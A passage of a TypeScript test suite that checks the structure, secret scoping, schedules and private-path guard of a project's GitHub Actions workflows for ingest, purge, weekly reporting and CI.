    expect(step('ingest.yml', 'plan', (candidate) => candidate.id === 'plan').env).toEqual({
      DATABASE_URL: '${{ secrets.DATABASE_URL }}',
      ALLOW_REMOTE_DB: '${{ vars.ALLOW_REMOTE_DB }}',
    });
    const ingestStep = step('ingest.yml', 'ingest', (candidate) => /npm run ingest/.test(candidate.run ?? ''));
    expect(ingestStep.env).toEqual({
      DATABASE_URL: '${{ secrets.DATABASE_URL }}',
      ALLOW_REMOTE_DB: '${{ vars.ALLOW_REMOTE_DB }}',
      RUN_ID: '${{ github.run_id }}-${{ github.run_attempt }}',
      SHARD_INDEX: '${{ matrix.shard }}',
      SHARD_COUNT: '${{ needs.plan.outputs.shard-count }}',
    });
    const ingestRun = ingestStep.run ?? '';
    expect(ingestRun).toContain('npm run ingest');
    expect(ingestRun).toContain('GITHUB_STEP_SUMMARY');
    const publishStep = step('ingest.yml', 'publish', (candidate) => /npm run publish/.test(candidate.run ?? ''));
    expect(publishStep.env).toEqual({
      DATABASE_URL: '${{ secrets.DATABASE_URL }}',
      ALLOW_REMOTE_DB: '${{ vars.ALLOW_REMOTE_DB }}',
      BLOB_READ_WRITE_TOKEN: '${{ secrets.BLOB_READ_WRITE_TOKEN }}',
      KV_REST_API_URL: '${{ secrets.KV_REST_API_URL }}',
      KV_REST_API_TOKEN: '${{ secrets.KV_REST_API_TOKEN }}',
      REVALIDATE_SECRET: '${{ secrets.REVALIDATE_SECRET }}',
      SNAPSHOT_REVALIDATE_URL: '${{ vars.SNAPSHOT_REVALIDATE_URL }}',
      VERCEL_AUTOMATION_BYPASS_SECRET: '${{ secrets.VERCEL_AUTOMATION_BYPASS_SECRET }}',
      SNAPSHOT_DIR: '${{ runner.temp }}/ancora-snapshot',
    });
    for (const candidate of parsed.jobs.publish.steps ?? []) {
      if (candidate.run !== 'npm ci' && !/npm run publish/.test(candidate.run ?? '')) expect(candidate.env).toBeUndefined();
    }
  });
});

describe('purge.yml', () => {
  it('is daily at 03:17 UTC with direct DATABASE_URL, ALLOW_REMOTE_DB and npm run purge', () => {
    const parsed = doc('purge.yml');
    expect(Object.keys(parsed.on as Record<string, unknown>).sort()).toEqual(['schedule', 'workflow_dispatch']);
    const jobs = parsed.jobs;
    expect(Object.keys(jobs)).toEqual(['purge']);
    const job = jobs.purge;
    expect(job['timeout-minutes']).toBe(15);
    expect(job.env).toBeUndefined();
    expect(parsed.concurrency).toEqual({ group: 'purge', 'cancel-in-progress': false });
    const purgeStep = step('purge.yml', 'purge', (candidate) => /npm run purge/.test(candidate.run ?? ''));
    expect(purgeStep.env).toEqual({
      DATABASE_URL: '${{ secrets.DATABASE_URL }}',
      ALLOW_REMOTE_DB: '${{ vars.ALLOW_REMOTE_DB }}',
    });
    for (const candidate of job.steps ?? []) {
      if (!/npm run purge/.test(candidate.run ?? '')) expect(candidate.env, candidate.name ?? candidate.uses ?? candidate.run).toBeUndefined();
    }
    const run = purgeStep.run ?? '';
    expect(run).toContain('npm run purge');
    expect(run).toContain('GITHUB_STEP_SUMMARY');
    expect(run).not.toMatch(/purge\.ts|-pooler/);
  });
});

describe('report.yml (weekly report with freshness inside)', () => {
  it('is weekly Monday 07:23 UTC, runs freshness --live first, then report --freshness', () => {
    const parsed = doc('report.yml');
    const triggers = parsed.on as Record<string, unknown>;
    expect(Object.keys(triggers).sort()).toEqual(['schedule', 'workflow_dispatch']);
    expect((triggers.schedule as { cron: string }[])[0].cron).toBe('23 7 * * 1');
    expect(Object.keys(parsed.jobs)).toEqual(['report']);
    const job = parsed.jobs.report;
    expect(job['timeout-minutes']).toBe(20);
    expect(job.env).toBeUndefined();
    expect(parsed.concurrency).toEqual({ group: 'report', 'cancel-in-progress': false });
    const steps = job.steps ?? [];
    const freshnessIndex = steps.findIndex((candidate) => /npm run freshness/.test(candidate.run ?? ''));
    const reportIndex = steps.findIndex((candidate) => /npm run report/.test(candidate.run ?? ''));
    expect(freshnessIndex).toBeGreaterThanOrEqual(0);
    expect(reportIndex).toBeGreaterThan(freshnessIndex);
    expect(steps[freshnessIndex].env).toEqual({
      DATABASE_URL: '${{ secrets.DATABASE_URL }}',
      ALLOW_REMOTE_DB: '${{ vars.ALLOW_REMOTE_DB }}',
    });
    expect(steps[reportIndex].env).toEqual({
      DATABASE_URL: '${{ secrets.DATABASE_URL }}',
      ALLOW_REMOTE_DB: '${{ vars.ALLOW_REMOTE_DB }}',
    });
    expect(String(steps[freshnessIndex].run)).toContain('--live');
    expect(String(steps[reportIndex].run)).toContain('--freshness');
    expect(String(steps[reportIndex].run)).toContain('GITHUB_STEP_SUMMARY');

    const artifact = steps.find((candidate) => (candidate.uses ?? '').startsWith('actions/upload-artifact@'));
    expect(artifact).toBeDefined();
    expect(artifact?.with?.['retention-days']).toBe(30);
    expect(String(artifact?.with?.path)).toContain('weekly-report.md');
    expect(artifact?.env).toBeUndefined();
    for (const candidate of steps) {
      if (!/npm run (?:freshness|report)/.test(candidate.run ?? '')) expect(candidate.env).toBeUndefined();
    }
    expect(baseline['report.yml']).not.toMatch(/\bgit\s+(?:commit|push)\b/);
    expect(baseline['report.yml']).not.toMatch(/\bgh\s+issue\s+create\b/);
  });

  it('rejects a report workflow that commits, pushes or opens issues', () => {
    expect(mutate('report.yml', '          cat "$report_file" >> "$GITHUB_STEP_SUMMARY"\n', '          cat "$report_file" >> "$GITHUB_STEP_SUMMARY"\n          git push\n')).toEqual(
      expect.arrayContaining([expect.stringMatching(/report workflow must not commit or push/)]),
    );
  });
});

describe('ci.yml keeps its hardened shape and runs the workflow check', () => {
  it('runs npm run check:workflows after npm ci', () => {
    const runSteps = (doc('ci.yml').jobs.check.steps ?? []).map((candidate) => candidate.run).filter((value): value is string => typeof value === 'string');
    const installIndex = runSteps.indexOf('npm ci');
    const checkIndex = runSteps.indexOf('npm run check:workflows');
    expect(installIndex).toBeGreaterThanOrEqual(0);
    expect(checkIndex).toBeGreaterThan(installIndex);
  });

  it('has no secrets and its triggers stay push(main)+pull_request', () => {
    const parsed = doc('ci.yml');
    expect(baseline['ci.yml']).not.toMatch(/secrets\./);
    expect(Object.keys(parsed.on as Record<string, unknown>).sort()).toEqual(['pull_request', 'push']);
    expect(parsed.jobs.check['timeout-minutes']).toBe(30);
    expect(parsed.permissions).toEqual({ contents: 'read' });
  });

  it('guards against private paths and ids by class, allowing only the GitHub runner home', () => {
    const guardStep = step('ci.yml', 'check', (candidate) => candidate.name === 'Guard against private paths and ids');
    const run = guardStep.run ?? '';
    const match = /git grep -nIE '([^']+)'/.exec(run);
    expect(match, 'ci.yml must keep the git grep guard step').not.toBeNull();
    const pattern = (match as RegExpExecArray)[1];
    for (const excluded of [
      ':!docs/repo-cleanup.md',
      ':!docs/briefs/row-cl1a.md',
      ':!docs/briefs/check-row-cl1a.md',
      ':!docs/reviews/rows.md',
      ':!pipeline/classifier/rules.versioning.test.ts',
      ':!.github/workflows/ci.yml',
    ]) {
      expect(run).toContain(excluded);
    }

    const guard = new RegExp(pattern);
    const matched: [string, string][] = [
      ['macOS home path', ['', 'Users', 'someone', 'work', 'file.ts'].join('/')],
      ['Linux home path', ['', 'home', 'someone', 'work', 'file.ts'].join('/')],
      ['UUID-looking provider id', 'codex_' + '00000000-0000-4000-8000-000000000001'],
      ['mcp id', 'mcp:' + '11111111-1111-4111-8111-111111111111'],
      ['runner-like home name', '/Users/' + 'runner2/work'],
    ];
    for (const [label, value] of matched) {
      expect(guard.test(value), `${label} must match the CI guard`).toBe(true);
    }

    const allowed: [string, string][] = [
      ['normal path', 'src/app/page.tsx'],
      ['GitHub macOS runner home', '/Users/runner/'],
      ['GitHub Linux runner home', '/home/runner/'],
      ['GitHub runner work path', '/Users/runner/work/repo/repo'],
      ['a generic UUID (used in test data and migration metadata)', '644fb99e-9fbc-4a8c-9f6a-2a3334808ad5'],
    ];
    for (const [label, value] of allowed) {
      expect(guard.test(value), `${label} must not match the CI guard`).toBe(false);
    }
  });
});
